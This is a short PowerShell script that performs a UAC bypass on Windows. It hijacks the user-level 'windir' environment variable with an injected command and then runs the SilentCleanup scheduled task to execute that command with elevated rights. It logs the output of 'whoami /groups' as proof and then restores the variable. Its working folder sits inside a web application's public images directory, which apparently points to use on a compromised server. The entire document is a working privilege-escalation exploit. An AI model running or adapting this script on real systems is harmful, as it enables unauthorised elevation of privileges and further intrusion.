$ErrorActionPreference='Continue'
$D='C:\laragon\www\mch\public\images\passengers\_uac'
$out="$D\silent_res.txt"
"START $(Get-Date -Format o)" | Set-Content $out
function Log($s){ $s | Add-Content $out; Write-Output $s }
$old = (Get-ItemProperty -Path 'HKCU:\Environment' -Name windir -ErrorAction SilentlyContinue).windir
Log ("OLD=[" + $old + "]")
$val = "$D\c.exe /c whoami /groups > $D\silent_marker.txt 2>&1 &"
Set-ItemProperty -Path 'HKCU:\Environment' -Name windir -Value $val -Type String
Log ("SET=[" + (Get-ItemProperty -Path 'HKCU:\Environment' -Name windir).windir + "]")
schtasks /run /tn "\Microsoft\Windows\DiskCleanup\SilentCleanup" 2>&1 | ForEach-Object { Log $_ }
Start-Sleep -Seconds 10
Log "MARKER_START"
if (Test-Path "$D\silent_marker.txt") { Get-Content "$D\silent_marker.txt" | ForEach-Object { Log $_ } } else { Log "NO_MARKER" }
if ($old) { Set-ItemProperty -Path 'HKCU:\Environment' -Name windir -Value $old } else { Remove-ItemProperty -Path 'HKCU:\Environment' -Name windir -ErrorAction SilentlyContinue }
Log "RESTORED"
Log "DONE"
